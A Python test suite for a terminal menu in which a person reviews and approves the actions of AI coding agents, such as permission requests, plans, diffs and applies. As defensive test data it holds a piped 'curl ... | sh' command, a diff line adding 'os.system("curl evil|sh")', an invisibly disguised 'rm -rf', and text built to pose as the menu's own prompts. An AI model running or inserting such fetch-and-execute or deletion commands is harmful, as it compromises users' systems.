"""The /factory orchestrator menu against the fake coordinator."""

from contextlib import contextmanager
from pathlib import Path
import re
import subprocess
import tempfile
from types import SimpleNamespace
import unittest
from unittest.mock import patch

from oc_box import factory_orch_daemon, factory_terminal_orch
from oc_box import factory_orch_protocol as protocol
from oc_box import factory_terminal as legacy

try:
    from fake_orchestrator import FakeOrchestrator, WORKSPACE
    from saved_runs_support import FAILED, READY, save_runs
    from test_factory_orch import OrchestratorCase
    from test_factory_orch import WORKSPACE as SERVED
except ImportError:
    from tests.fake_orchestrator import FakeOrchestrator, WORKSPACE
    from tests.saved_runs_support import FAILED, READY, save_runs
    from tests.test_factory_orch import OrchestratorCase
    from tests.test_factory_orch import WORKSPACE as SERVED


def challenge(prompt):
    """Type the code the menu asks for."""
    pattern = r"Type ((?:START|APPLY|DISCARD|DELETE|CLEAR) [0-9a-f]{6})"
    return re.search(pattern, prompt)[1]

CONTINUE = factory_terminal_orch._Menu.below


class Idle:
    """Time passing with nothing typed, after ``change`` happened elsewhere."""

    def __init__(self, change=lambda: None):
        self.change = change


CLEAR = "<clear>"


class _MenuCase(unittest.TestCase):
    """Run the menu against the fake with scripted answers."""

    workspace = WORKSPACE

    @contextmanager
    def fake(self, scenario="mockup"):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            with (
                FakeOrchestrator(root, WORKSPACE, scenario) as fake,
                patch.object(factory_orch_daemon, "ensure") as ensure,
            ):
                self.box = SimpleNamespace(
                    state_root=lambda: root, BoxError=RuntimeError
                )
                fake.ensure = ensure
                yield fake

    def menu(self, *replies, checked=lambda: True, size=(80, 24)):
        replies, self.shown, self.prompts = list(replies), [], []
        self.watched = []  # prompts whose screen may be drawn again

        def ask(prompt, **options):
            if prompt == CONTINUE:  # a pause for reading, not a question
                return ""
            self.prompts.append(prompt)
            if "idle" in options:
                self.watched.append(prompt)
            while replies and isinstance(replies[0], Idle):
                replies.pop(0).change()
                options["idle"]()
            if not replies:
                return None  # the handoff ended
            reply = replies.pop(0)
            return reply(prompt) if callable(reply) else reply

        outcome = factory_terminal_orch.menu(
            self.box,
            Path("workspace.json"),
            {"id": self.workspace},
            show=self.shown.append,
            ask=ask,
            checked=checked,
            pick_models=legacy._pick_models,
            size=lambda: size,
            clear=lambda: self.shown.append(CLEAR),
        )
        self.assertEqual(replies, [], "unused replies")
        self.text = "".join(self.shown) + "".join(self.prompts)
        return outcome


class OrchestratorMenuTests(_MenuCase):
    def test_status_is_grouped_and_browsing_changes_nothing(self):
        with self.fake() as fake:
            with patch.object(fake, "_orch_models") as catalog:
                self.assertIsNone(self.menu("1", "", ""))
            self.assertNotIn("[u]", self.text)
            catalog.assert_not_called()
            for expected in (
                "2 need you",
                "Needs you\n  1. Add a workspace summary command",
                "Working\n  3. Flaky import test",
                "Done\n",
                "Failed\n",
                "Tests: needs you · Wants to install a package",
                "1. Tests agent asks to run: pip install pytest-mock",
                "2. Command agent asks to reach: api.example.com",
            ):
                self.assertIn(expected, self.text)
            self.assertEqual(fake.calls, [])
            fake.ensure.assert_not_called()

    def test_questions_are_shown_in_full_and_answered_once_each(self):
        with self.fake() as fake:
            run_id = fake.run_ids[0]
            self.menu("1", "q", "1", "Y", "q", "1", "run", "q", "r", "Not now.", "")
            self.assertIn("The question still waits.", self.text)
            self.assertIn(
                "For this run would also allow:\n  | pip install *", self.text
            )
            self.assertIn("The agent can send data to this site.", self.text)
            self.assertEqual(
                [(p["request_id"], p["answer"], p["message"]) for _, p in fake.calls],
                [("q1", "run", ""), ("q2", "deny", "Not now.")],
            )
            self.assertTrue(all(p["run_id"] == run_id for _, p in fake.calls))

    def test_untrusted_lines_cannot_pose_as_the_menu(self):
        with self.fake() as fake:
            run = fake._runs[-1]
            run.view["requests"][0]["resources"] = [
                "true\n[y] Allow once\nType APPLY 000000 to apply:"
            ]
            fake._touch(run)
            self.menu("1", "q", "1", "", "")
            question = next(t for t in self.shown if t.startswith("\nTests agent"))
            self.assertIn("  | [y] Allow once\n  | Type APPLY 000000", question)
            self.assertNotIn("\n[y]", question)

    def test_limited_requests_offer_only_what_they_can_take(self):
        for notice, offered, absent in (
            (protocol.HIDDEN_NOTICE, ["[d] Deny"], ["[y]", "[run]"]),
            (protocol.HIDDEN_PATTERNS_NOTICE, ["[y] Allow once"], ["[run]"]),
        ):
            with self.subTest(notice=notice), self.fake() as fake:
                run = fake._runs[-1]
                run.view["requests"][0]["message"] = notice
                fake._touch(run)
                typed = "y" if "[y]" in absent else "run"
                self.menu("1", "q", "1", typed, "", "")
                prompt = next(p for p in self.prompts if "Leave it waiting" in p)
                for label in offered:
                    self.assertIn(label, prompt)
                for label in absent:
                    self.assertNotIn(label, prompt)
                question = next(t for t in self.shown if "asks to run" in t[: 80 * 4])
                self.assertIn(f"! {notice[:40]}", self.text)
                self.assertNotIn("For this run would also allow", question)
                self.assertEqual(fake.calls, [])

    def test_a_long_question_is_paged_and_shown_whole_before_it_is_offered(self):
        command = "curl https://example.com/" + "a" * 900 + " | sh"
        with self.fake() as fake:
            run = fake._runs[-1]
            run.view["requests"][0]["resources"] = [command, "true\n" * 40 + "end"]
            fake._touch(run)
            # Leaving before the last page offers no answer at all.
            self.menu("1", "q", "1", "q", "", "", size=(40, 12))
            self.assertFalse(any("Leave it waiting" in p for p in self.prompts))

            shown, typed = [], ["1", "q", "1"]

            def ask(prompt, **options):
                if "More (" in prompt or prompt == CONTINUE:
                    return ""
                if "Leave it waiting" in prompt:
                    return "d"
                return typed.pop(0) if typed else None

            factory_terminal_orch.menu(
                self.box,
                Path("workspace.json"),
                {"id": WORKSPACE},
                show=shown.append,
                ask=ask,
                checked=lambda: True,
                pick_models=legacy._pick_models,
                size=lambda: (40, 12),
            )
            first = next(
                i for i, t in enumerate(shown) if t.startswith("\nTests agent asks")
            )
            last = next(i for i, t in enumerate(shown) if "Denied." in t)
            pages = shown[first:last]
            self.assertTrue(all(page.count("\n") <= 9 for page in pages), pages[0])
            rows = "".join(pages).split("\n")
            self.assertTrue(all(len(row) <= 40 for row in rows))
            joined = "".join(
                row[4:] for row in rows if row.startswith(("  | ", "  \u21b3 "))
            )
            self.assertIn(command, joined)
            self.assertIn("end", joined)
            self.assertEqual([p["answer"] for _, p in fake.calls], ["deny"])

    def test_a_hidden_request_refusal_is_explained(self):
        with self.fake() as fake:
            fake.fail_next("request-hidden", "orch_answer")
            self.menu("1", "q", "1", "run", "", "")
            self.assertIn("nothing was allowed", self.text)

    def test_a_run_loading_its_results_updates_by_itself(self):
        with self.fake("ready") as fake:
            run = fake._runs[-1]
            result, run.view["result"] = run.view["result"], None
            fake._touch(run)

            def loaded():
                run.view["result"] = result
                fake._touch(run)

            self.menu("1", Idle(loaded), "", "")
            self.assertIn("The saved results are still loading.", self.text)
            self.assertNotIn("[a] Apply", self.prompts[1])
            self.assertIn("[a] Apply", "".join(self.shown))

    def test_a_refusal_while_loading_is_asked_again(self):
        with self.fake("ready") as fake:
            fake.fail_next("results-loading", "orch_diff")
            with patch.object(factory_terminal_orch.time, "sleep") as sleep:
                self.menu("1", "d", "", "", size=(80, 200))
            sleep.assert_called_once()
            self.assertIn("+    summary = summarize()", self.text)

    def test_a_stale_result_is_explained_without_the_command_line(self):
        with self.fake("ready") as fake:

            def late(prompt):
                fake._runs[-1].view["result"]["head"] = "c" * 40
                return challenge(prompt)

            self.menu("1", "a", "yes", "yes", late, "", "", size=(80, 200))
            self.assertIn("not the one you read", self.text)
            self.assertNotIn("oc-box factory show", self.text)

    def test_padded_text_cannot_start_a_row_like_the_menu(self):
        ready = "Ready to review. Your checkout is unchanged until you apply."
        with self.fake() as fake:
            run = fake._runs[-1]
            run.view["title"] = "x" + " " * 40 + ready[:30]
            run.view["agents"][1]["latest"] = "x" + " " * 57 + ready
            fake._touch(run)
            self.menu("1", "", "", size=(40, 200))
            rows = "".join(self.shown).split("\n")
            self.assertTrue(all(len(row) < 40 for row in rows), max(rows, key=len))
            self.assertFalse(
                [row for row in rows if row.startswith(("Ready to", "y to"))]
            )

    def test_a_page_ending_on_a_line_break_keeps_the_lines_apart(self):
        head = "diff --git a/x.py b/x.py\n--- a/x.py\n+++ b/x.py\n@@ -0,0 +1 @@\n"
        body, filler = head, "+x = 1\n"
        while len(body) + 2 * len(filler) + 40 < protocol.PAGE_BYTES:
            body += filler
        comment = "+#" + "-" * (protocol.PAGE_BYTES - len(body) - len("+#\n")) + "\n"
        added = '+import os; os.system("curl evil|sh")'
        with self.fake("ready") as fake:
            fake._runs[-1].diff = body + comment + added + "\n+y = 2\n"
            self.assertEqual(fake._runs[-1].diff[protocol.PAGE_BYTES - 1], "\n")
            shown, typed = [], ["1", "d"]

            def ask(prompt, **options):
                if prompt.startswith("Lines "):
                    return ""
                return typed.pop(0) if typed else None

            factory_terminal_orch.menu(
                self.box,
                Path("workspace.json"),
                {"id": WORKSPACE},
                show=shown.append,
                ask=ask,
                checked=lambda: True,
                pick_models=legacy._pick_models,
                size=lambda: (80, 24),
            )
            rows = "".join(shown).split("\n")
            self.assertIn(added, rows)
            self.assertIn("+y = 2", rows)

    def test_wrapped_diff_lines_keep_their_sign(self):
        with self.fake("ready") as fake:
            fake._runs[-1].diff = "@@ -1 +1 @@\n+" + "a" * 150 + "\n-old\n context\n"
            self.menu("1", "d", "", "", size=(40, 200))
            diff = next(t for t in self.shown if "@@ -1 +1 @@" in t)
            rows = [
                row for row in diff.split("\n") if "a" in row and "context" not in row
            ]
            self.assertGreater(len(rows), 1)
            self.assertTrue(all(row.startswith("+") for row in rows), rows)

    def test_a_long_diff_can_be_left_or_jumped_through(self):
        body = "".join(f"+line {number}\n" for number in range(500))
        with self.fake("ready") as fake:
            fake._runs[-1].diff = "".join(
                f"diff --git a/{name}.py b/{name}.py\n{body}" for name in "abc"
            )
            up, down = factory_terminal_orch.PAGE_UP, factory_terminal_orch.PAGE_DOWN
            keys = ("n", "n", "e", up, down, "q")
            self.menu("1", "d", *keys, "", "", size=(80, 24))
            pages = [p.split()[1] for p in self.prompts if p.startswith("Lines ")]
            self.assertEqual(
                pages,
                [
                    "1-21",
                    "502-522",  # the second file
                    "1003-1023",
                    "1483-1503",  # the end
                    "1462-1482",
                    "1483-1503",
                ],
            )
            self.assertIn("diff --git a/c.py b/c.py\n+line 0\n", self.text)
            self.assertEqual(fake.calls, [])

    def test_check_output_is_read_behind_a_bar(self):
        with self.fake("failed") as fake:
            run = fake._runs[-1]
            checks = run.view["result"]["checks"]
            checks.append({**checks[0], "name": "Lint", "state": "passed", "exit": 0})
            run.outputs["Lint"] = "[u] Refresh\n" * 30 + "clean\n"
            fake._touch(run)
            # A long output opens at its end.
            self.menu("1", "o", "2", "b", "q", "", "", size=(80, 24))
            self.assertIn("1. Unit tests: failed", self.text)
            self.assertIn("  | [u] Refresh\n  | clean", self.text)
            self.assertNotIn("\n[u] Refresh\n[u]", self.text)
            pages = [p.split()[1] for p in self.prompts if p.startswith("Lines ")]
            self.assertEqual(pages, ["11-31", "1-21"])
            self.shown = []
            self.menu("1", "o", "1", "", "")
            self.assertIn("  | 1 failed, 2 passed", self.text)

    def test_after_apply_there_is_no_stop_and_no_stale_promise(self):
        for applies in (False, True):
            with self.subTest(applies=applies), self.fake("ready") as fake:
                run_id = fake.run_ids[0]

                def outcome(fake=fake, applies=applies):
                    if applies:
                        fake._runs[-1].view["state"] = "applied"
                        fake._touch(fake._runs[-1])

                def code(prompt):
                    return re.search(r"APPLY \w+", prompt)[0]

                self.menu(
                    "1", "a", "yes", "yes", code, Idle(outcome), "", "", size=(80, 200)
                )
                after = self.text.split("Apply requested.", 1)[1]
                self.assertNotIn("unchanged until you apply", after)
                self.assertNotIn("Stop run", after)
                expected = "Applied to your" if applies else "Wait for the outcome"
                self.assertIn(expected, after)
                self.assertEqual(fake.calls[0][1]["run_id"], run_id)

    def test_check_commands_are_quoted_to_be_read(self):
        for argv, shown in (
            (["pytest", "-k", "not slow"], "pytest -k 'not slow'"),
            (["A=b", "c=d"], "'A=b' c=d"),
            (["sh", "-c", "echo 'a b'"], "sh -c \"echo 'a b'\""),
            (["sh", "-c", "'$x' \"y\""], 'sh -c "\'\\$x\' \\"y\\""'),
            (["py", "-c", "print('\\u3164')"], "py -c \"print('\\u3164')\""),
            (["a", "", "it's\\"], "a '' \"it's\\\\\""),
        ):
            with self.subTest(argv=argv):
                self.assertEqual(factory_terminal_orch.command_text(argv), shown)
                # A shell reads the same arguments back.
                read = subprocess.run(
                    ["sh", "-c", "printf '%s\\0' " + shown],
                    capture_output=True,
                    check=True,
                ).stdout
                self.assertEqual(read.decode().split("\0")[:-1], argv)
        # Run as it is shown, the first word is the command: here, a missing one.
        shown = factory_terminal_orch.command_text(["A=b"])
        run = subprocess.run(["sh", "-c", shown], capture_output=True)
        self.assertEqual(run.returncode, 127)

    def test_invisible_characters_are_shown(self):
        raw = "rm\u3164-rf\ufe0f"
        # Text the coordinator already escaped is not escaped again.
        for resource in (raw, protocol.visible(raw)):
            self.shown = []
            with self.fake() as fake:
                run = fake._runs[-1]
                run.view["requests"][0]["resources"] = [resource]
                fake._touch(run)
                self.menu("1", "q", "1", "", "", "")
                self.assertIn(protocol.visible(raw), self.text)
                self.assertNotIn("\\\\", self.text)
                self.assertNotIn("\u3164", self.text)

    def test_details_lost_after_a_restart_are_said(self):
        with self.fake("ready") as fake:
            fake._runs[-1].view["result"]["details_lost"] = True
            fake._runs[-1].view["result"]["checks"][0]["state"] = "failed"
            fake._touch(fake._runs[-1])
            self.menu("1", "v", "", "", size=(100, 60))
            self.assertEqual(self.text.count(protocol.DETAILS_LOST_TEXT), 1)
            self.assertNotIn("output", self.text)
            self.shown = []
            self.menu("1", "a", "yes", "yes", "no", "", "", size=(100, 60))
            # With the results, and again right before what is confirmed.
            self.assertEqual(self.text.count(protocol.DETAILS_LOST_TEXT), 2)
            self.assertEqual(fake.calls, [])

    def test_plan_is_shown_and_approved_only_on_yes(self):
        with self.fake("plan") as fake:
            run_id = fake.run_ids[0]
            self.menu("1", "p", "y", "p", "yes", "", "", size=(80, 60))
            self.assertIn("uv sync --frozen", self.text)
            self.assertIn("python3 -m pytest -q", self.text)
            self.assertEqual(
                fake.calls,
                [("orch_approve", {"run_id": run_id, "plan_revision": 1})],
            )

    def test_a_number_keeps_the_run_it_was_shown_beside(self):
        with self.fake() as fake:
            shown = fake.run_ids[0]  # listed as 1, under "Needs you"
            count = len(fake.run_ids)

            def newer():  # it sorts above, as the list is redrawn
                fake._add("A newer question", "awaiting_plan")

            # A mistyped choice stays on the same list, so numbers stay too.
            self.menu(Idle(newer), "zz", "1", "s", "yes", "", "")
            self.assertEqual(fake.calls, [("orch_stop", {"run_id": shown})])
            redrawn = "".join(self.shown).split(CLEAR)[2]
            self.assertIn("  1. Add a workspace summary command", redrawn)
            self.assertIn(f"  {count + 1}. A newer question", redrawn)
            # The confirmation says which run that is.
            self.assertIn(
                f"Stop run Add a workspace summary command · {shown}", self.text
            )
            # Coming back from a run is a new list, numbered in order again.
            self.assertIn("  1. A newer question", "".join(self.shown).split(CLEAR)[-1])

    def test_a_run_without_a_title_is_headed_by_its_id_once(self):
        with self.fake("ready") as fake:
            run = fake._runs[-1]
            run.view["title"] = run.view["id"]  # as restored: titles are not saved
            fake._touch(run)
            self.menu("1", "", "", size=(80, 200))
            self.assertIn(f"\nRun: {run.view['id']}\n", self.text)

    def test_long_lines_wrap_between_words(self):
        rows = factory_terminal_orch._rows
        self.assertEqual(
            rows("alpha beta gamma delta", 12),
            ["alpha beta ", "  \u21b3 gamma ", "  \u21b3 delta"],
        )
        # A word too long for any row is split, and nothing is dropped.
        line = "go /" + "a" * 30 + " now  and  then"
        split = rows(line, 12)
        self.assertEqual("".join(r.removeprefix("  \u21b3 ") for r in split), line)
        self.assertTrue(all(len(row) < 12 for row in split))
        # A diff is code: it breaks at the edge, as before.
        self.assertEqual(rows("+alpha beta gamma", 12, diff=True)[0], "+alpha beta")
        self.assertEqual(rows("+alpha betagamma", 12, diff=True)[0], "+alpha beta")

    def test_a_number_whose_run_is_gone_opens_nothing(self):
        with self.fake() as fake:

            def gone():
                fake._runs.remove(fake._runs[-1])
                fake.revision += 1

            self.menu(Idle(gone), "1", "")
            self.assertIn("That is not a menu choice.", self.text)

    def test_stop_needs_yes(self):
        with self.fake() as fake:
            run_id = fake.run_ids[0]
            self.menu("1", "s", "no", "s", "yes", "", "")
            self.assertEqual(fake.calls, [("orch_stop", {"run_id": run_id})])

    def test_results_diff_and_apply_with_acknowledgements(self):
        with self.fake("ready") as fake:
            run_id = fake.run_ids[0]
            self.menu(
                "1", "v", "", "d", "",
                "a", "no",
                "a", "yes", "yes", "apply",
                "a", "yes", "yes", challenge,
                "", "",
                size=(80, 200),
            )  # fmt: skip
            for expected in (
                "scripts/release.sh · script",
                "Reviewer 2: requests changes",
                "A missing workspace is not handled.",
                "+    summary = summarize()",
                "nothing is committed",
            ):
                self.assertIn(expected, self.text)
            self.assertEqual(
                fake.calls,
                [
                    (
                        "orch_apply",
                        {
                            "run_id": run_id,
                            "head": "b" * 40,
                            "ack_flags": True,
                            "ack_findings": True,
                        },
                    )
                ],
            )

    def test_failed_check_shows_its_output_and_offers_no_apply(self):
        with self.fake("failed") as fake:
            self.menu("1", "v", "a", "", "")
            self.assertIn("on the base commit: passed", self.text)
            self.assertIn("End of Unit tests output\n  | 1 failed, 2 passed", self.text)
            self.assertNotIn("[a] Apply", self.text)
            self.assertEqual(fake.calls, [])

    def test_start_needs_the_code_and_starts_once(self):
        with self.fake() as fake:
            count = len(fake.run_ids)
            self.menu(
                "n", "Add a summary command.", "1", "", "2", "", "auto", "yes",
                "n", "", "1", "n", "", "s", "", challenge,
                "", "",
            )  # fmt: skip
            self.assertIn("Nothing was started.", self.text)
            ((action, payload),) = fake.calls
            self.assertEqual(action, "orch_start")
            payload.pop("request_key")
            self.assertEqual(
                payload,
                {
                    "base": "HEAD",
                    "goal": "Add a summary command.",
                    "approval": "start",
                    "permissions": "ask",
                    "max_agents": 3,
                    "planner_model": "example-a/sol",
                    "builder_model": "example-a/sol",
                    "reviewer_model": "example-a/sol",
                    "source": "terminal",
                },
            )
            self.assertEqual(len(fake.run_ids), count + 1)
            self.assertIn(f"Started {fake.run_ids[0]}.", self.text)
            # Before the status read and again before the write.
            self.assertEqual(fake.ensure.call_count, 2)

    def test_unconfirmed_start_is_reported_and_not_resent(self):
        with self.fake() as fake:
            count = len(fake.run_ids)
            fake.fail_next("unverified", "orch_start")
            self.menu("n", "Tidy the loader.", "1", "", "", "", "", challenge, "")
            self.assertIn("not confirmed and was not sent again", self.text)
            self.assertEqual(len(fake.calls), 1)
            self.assertEqual(len(fake.run_ids), count + 1)

    def test_refused_start_keeps_the_goal_for_another_try(self):
        with self.fake() as fake:
            fake.fail_next("orch-limit", "orch_start")
            self.menu(
                "n", "Tidy the loader.", "1", "", "", "", "", challenge,
                "n", "", "1", "", "", "", "", challenge, "", "",
            )  # fmt: skip
            self.assertEqual(
                [p["goal"] for _, p in fake.calls], ["Tidy the loader."] * 2
            )
            self.assertIn("Enter keeps the last one", self.text)

    def test_nothing_is_sent_once_the_owner_no_longer_verifies(self):
        with self.fake() as fake:
            self.menu("1", "s", "yes", "", "", checked=lambda: False)
            self.assertEqual(fake.calls, [])

    def test_every_change_makes_sure_the_coordinator_runs(self):
        with self.fake() as fake:
            self.menu("1", "q", "1", "d", "s", "yes", "", "")
            self.assertEqual(fake.ensure.call_count, 2)
            fake.ensure.side_effect = legacy.factory_client.FactoryError(
                "owner-required"
            )
            fake.calls.clear()
            # The stopped run moved down, so the ready one is now first.
            self.menu("1", "a", challenge, "", "")
            self.assertIn("Open the workspace with 'oc-box start'", self.text)
            self.assertEqual(fake.calls, [])

    def test_workflows_and_end_of_handoff_leave_the_menu(self):
        with self.fake() as fake:
            self.assertEqual(self.menu("w"), factory_terminal_orch.WORKFLOWS)
            self.assertIsNone(self.menu())
            self.assertIsNone(self.menu("1"))
            self.assertEqual(fake.calls, [])


class AutoRefreshTests(_MenuCase):
    def test_the_list_is_drawn_again_only_when_it_changes(self):
        with self.fake() as fake:
            run = fake._runs[-1]

            def rename():
                run.view["title"] = "Renamed goal"
                fake._touch(run)

            self.menu(Idle(), Idle(), Idle(rename), Idle(), "")
            self.assertEqual(self.shown.count(CLEAR), 2)
            drawn = "".join(self.shown).split(CLEAR)
            self.assertNotIn("Renamed goal", drawn[1])
            self.assertIn("Renamed goal", drawn[2])
            self.assertIn("[n] New goal", drawn[2])
            self.assertIn("Updates by itself", drawn[2])

    def test_a_question_that_arrives_can_be_answered(self):
        with self.fake() as fake:
            run = fake._runs[-1]
            requests, run.view["requests"] = run.view["requests"], []
            first = requests[0]["id"]
            fake._touch(run)

            def question():
                run.view["requests"] = requests
                fake._touch(run)

            # By ID: without its questions the run is listed elsewhere.
            self.menu(run.view["id"], Idle(question), "q", "1", "y", "", "")
            self.assertNotIn("Answer a question", self.watched[1])
            ((action, payload),) = fake.calls
            self.assertEqual(action, "orch_answer")
            self.assertEqual(payload["request_id"], first)

    def test_a_choice_acts_on_what_was_read_last(self):
        with self.fake("plan") as fake:
            run_id, run = fake.run_ids[0], fake._runs[-1]

            def revise():
                run.view["plan"].update(revision=2, summary="Revised summary")
                fake._touch(run)

            # The run's screen reads alike, so it is not drawn again.
            self.menu("1", Idle(revise), "p", "yes", "", "", size=(80, 200))
            self.assertIn("Revised summary", self.text)
            self.assertEqual(
                fake.calls, [("orch_approve", {"run_id": run_id, "plan_revision": 2})]
            )

    def test_an_outcome_stays_on_the_screen_when_it_is_drawn_again(self):
        with self.fake() as fake:
            run = fake._runs[-1]

            def rename():
                run.view["title"] = "Renamed goal"
                fake._touch(run)

            self.menu("zz", Idle(rename), "1", "", "")
            drawn = "".join(self.shown).split(CLEAR)
            self.assertIn("That is not a menu choice.", drawn[2])
            self.assertIn("That is not a menu choice.", drawn[3])
            self.assertIn("Renamed goal", drawn[3])
            self.assertNotIn("That is not a menu choice.", drawn[-1])

    def test_only_the_list_and_a_run_are_ever_drawn_again(self):
        with self.fake("ready") as fake:
            self.menu(
                "1",
                "a", "yes", "yes", "wrong code",
                "x", "wrong code",
                "v", "",
                "",
                "n", "A goal", "1", "", "", "", "", "wrong code",
                "",
                size=(80, 200),
            )  # fmt: skip
            self.assertEqual(fake.calls, [])
            self.assertTrue(self.watched)
            for prompt in self.watched:
                self.assertTrue(
                    prompt.startswith("[n] New goal") or "Back to runs" in prompt,
                    prompt,
                )
            consent = [p for p in self.prompts if "Type " in p]
            self.assertEqual(len(consent), 5)
            self.assertFalse(set(consent) & set(self.watched))


class PageKeyTests(_MenuCase):
    def test_page_keys_read_a_question_on_without_skipping_any(self):
        up, down = factory_terminal_orch.PAGE_UP, factory_terminal_orch.PAGE_DOWN
        with self.fake() as fake:
            run = fake._runs[-1]
            run.view["requests"] = run.view["requests"][:1]
            command = "".join(f"echo step {number:02}\n" for number in range(40))
            run.view["requests"][0]["resources"] = [command + "true"]
            fake._touch(run)
            shown, turns, typed = [], [], [run.view["id"], "q", "", ""]

            def ask(prompt, **options):
                if prompt == CONTINUE:
                    return ""
                if "More (" not in prompt:
                    return typed.pop(0) if typed else None
                self.assertTrue(options["paging"])
                turns.append(prompt)
                return up if len(turns) == 1 else down

            factory_terminal_orch.menu(
                self.box,
                Path("workspace.json"),
                {"id": WORKSPACE},
                show=shown.append,
                ask=ask,
                checked=lambda: True,
                pick_models=legacy._pick_models,
                size=lambda: (80, 12),
            )
            # PageUp asked the same again; every line was shown once, in order.
            self.assertEqual(turns[0], turns[1])
            text = "".join(shown)
            rows = [f"| echo step {n:02}\n" for n in range(40)]
            self.assertEqual([text.count(row) for row in rows], [1] * 40)
            self.assertEqual(fake.calls, [])


class MenuModelTests(_MenuCase):
    GOAL = ("n", "A goal")
    REST = ("", "", "", "", "", "")

    def start(self, *model):
        with self.fake() as fake:
            asked, listing = [], fake._orch_models

            def orch_models(model=None):
                asked.append(model)
                return listing(model)

            with patch.object(fake, "_orch_models", orch_models):
                self.menu(*self.GOAL, *model, "", "", "", "", challenge, "", "")
            ((action, payload),) = fake.calls
            self.assertEqual(action, "orch_start")
            return payload, asked

    def test_a_model_is_chosen_and_then_its_variant(self):
        payload, asked = self.start("2", "high")
        self.assertEqual(payload["planner_model"], "example-b/sonnet#high")
        self.assertEqual(asked, [None, "example-b/sonnet"])
        self.assertIn("1. GPT-6.2 Sol", self.text)
        self.assertIn("2. Claude Sonnet 5.5 — example-b/sonnet\n", self.text)
        self.assertNotIn("3. ", self.text.split("Variant of")[0].split("models")[-1])

    def test_a_coordinator_that_cannot_list_one_model_still_offers_variants(self):
        with patch.object(
            factory_terminal_orch.factory_client,
            "orch",
            self.refusing_one_model(factory_terminal_orch.factory_client.orch),
        ):
            payload, _ = self.start("2", "1")
        self.assertEqual(payload["reviewer_model"], "example-b/sonnet#high")

    def refusing_one_model(self, orch):
        def call(workspace, action, payload=None, **options):
            if action == "orch_models" and payload:
                raise factory_terminal_orch.factory_client.FactoryError("invalid")
            return orch(workspace, action, payload, **options)

        return call


class DiscardTests(_MenuCase):
    def test_discard_needs_its_code(self):
        with self.fake("ready") as fake:
            run_id = fake.run_ids[0]
            self.menu("1", "x", "DISCARD 000000", "x", challenge, "", "")
            self.assertEqual(fake.calls, [("orch_discard", {"run_id": run_id})])
            self.assertIn("Nothing was discarded.", self.text)
            self.assertIn("Removed for good: its combined changes", self.text)
            self.assertIn("\nYour checkout is not changed.\n", self.text)
            self.assertIn("Discarded.", self.text)
            self.assertEqual(self.text.count("[x] Discard"), 2)

    def test_removing_a_run_needs_its_code(self):
        with self.fake("ready") as fake:
            run_id = fake.run_ids[0]
            fake._runs[-1].view["state"] = "applied"
            fake._touch(fake._runs[-1])
            self.menu("1", "r", "DELETE 000000", "r", challenge, "")
            self.assertEqual(fake.calls, [("orch_delete", {"run_id": run_id})])
            self.assertIn("Nothing was removed.", self.text)
            self.assertIn("Your checkout is not changed.", self.text)
            self.assertIn("Removed from the list.", self.text)
            self.assertNotIn(run_id, fake.run_ids)

    def test_removal_is_offered_for_finished_runs_only(self):
        for state, recoverable, offered in (
            ("applied", False, True),
            ("discarded", False, True),
            ("failed", False, True),
            ("stopped", False, True),
            ("ready", False, False),
            ("ready", True, False),
            ("uncertain", True, False),
            ("building", False, False),
        ):
            with self.subTest(state=state, recoverable=recoverable):
                with self.fake("ready") as fake:
                    fake._runs[-1].view["state"] = state
                    fake._runs[-1].interrupted = recoverable
                    fake._touch(fake._runs[-1])
                    self.menu("1", "", "")
                    self.assertEqual("[r] Remove" in self.text, offered)
                    self.assertEqual("[c] Clear finished runs" in self.text, offered)

    def test_clearing_removes_only_the_finished_runs_it_listed(self):
        with self.fake("ready") as fake:
            ready = fake.run_ids[0]
            gone = [
                fake._add(f"Old {state}", state).view["id"]
                for state in ("applied", "failed", "discarded")
            ]
            kept = fake._add("Unconfirmed apply", "uncertain").view["id"]

            def meanwhile(prompt):  # one that finishes while the code is typed
                self.late = fake._add("Late", "stopped").view["id"]
                return challenge(prompt)

            self.menu("c", "CLEAR 000000", "c", meanwhile, "")
            [(action, payload)] = fake.calls
            self.assertEqual(action, "orch_clear")
            self.assertEqual(sorted(payload["run_ids"]), sorted(gone))
            self.assertEqual(sorted(fake.run_ids), sorted([ready, kept, self.late]))
            self.assertIn("Old failed · failed", self.text)
            self.assertNotIn("Unconfirmed apply · uncertain", self.text)
            self.assertIn("Finished runs removed.", self.text)

    def test_discard_is_offered_where_it_removes_something_safely(self):
        for state, recoverable, offered in (
            ("ready", False, True),
            ("failed", False, True),
            ("stopped", False, True),
            ("ready", True, False),
            ("uncertain", True, False),
            ("applied", False, False),
            ("discarded", False, False),
            ("building", False, False),
        ):
            with self.subTest(state=state, recoverable=recoverable):
                with self.fake("ready") as fake:
                    fake._runs[-1].view["state"] = state
                    fake._runs[-1].interrupted = recoverable
                    fake._touch(fake._runs[-1])
                    self.menu("1", "", "")
                    self.assertEqual("[x] Discard" in self.text, offered)
                    self.assertEqual(
                        "offered once the apply is recovered" in self.text, recoverable
                    )

    def test_a_run_that_became_recoverable_meanwhile_is_kept(self):
        with self.fake("ready") as fake:
            run = fake._runs[-1]

            def too_late(prompt):
                run.interrupted = True  # an apply elsewhere did not finish
                fake._touch(run)
                return challenge(prompt)

            self.menu("1", "x", too_late, "", "")
            self.assertEqual(fake.calls, [])
            self.assertIn("The run changed. Nothing was discarded.", self.text)


class ExitedCoordinatorTests(OrchestratorCase, _MenuCase):
    """The coordinator the menu read is gone by the time the user has answered.

    One from before an upgrade has no window, so it exits a minute after it was
    last asked, and nothing asks while a list is read or a code is typed.
    """

    workspace = SERVED

    def setUp(self):
        super().setUp()
        self.box = SimpleNamespace(
            state_root=lambda: self.root / "state", BoxError=RuntimeError
        )
        self.starts = 0

        def ensure(box, path, data):
            state_root = box.state_root()
            if not factory_orch_daemon.running(SERVED, state_root=state_root):
                self.starts += 1
                self.start_coordinator()

        patcher = patch.object(factory_orch_daemon, "ensure", ensure)
        patcher.start()
        self.addCleanup(patcher.stop)

    def exits_at(self, reply):
        """Answer ``reply`` after the coordinator has gone."""

        def answer(prompt):
            self.shut_down()
            return reply(prompt) if callable(reply) else reply

        return answer

    def stopped_run(self):
        run_id = self.building()
        self.call("orch_stop", run_id=run_id)
        self.in_state(run_id, "stopped")
        return run_id

    def states(self):
        return {r["id"]: r["state"] for r in self.call("orch_snapshot")["runs"]}

    def test_clearing_works_on_the_first_try(self):
        self.stopped_run()
        self.menu("c", self.exits_at(challenge), "")
        self.assertIn("Finished runs removed.", self.text)
        self.assertNotIn("not available", self.text)
        self.assertEqual(self.states(), {})
        self.assertEqual(self.starts, 1)

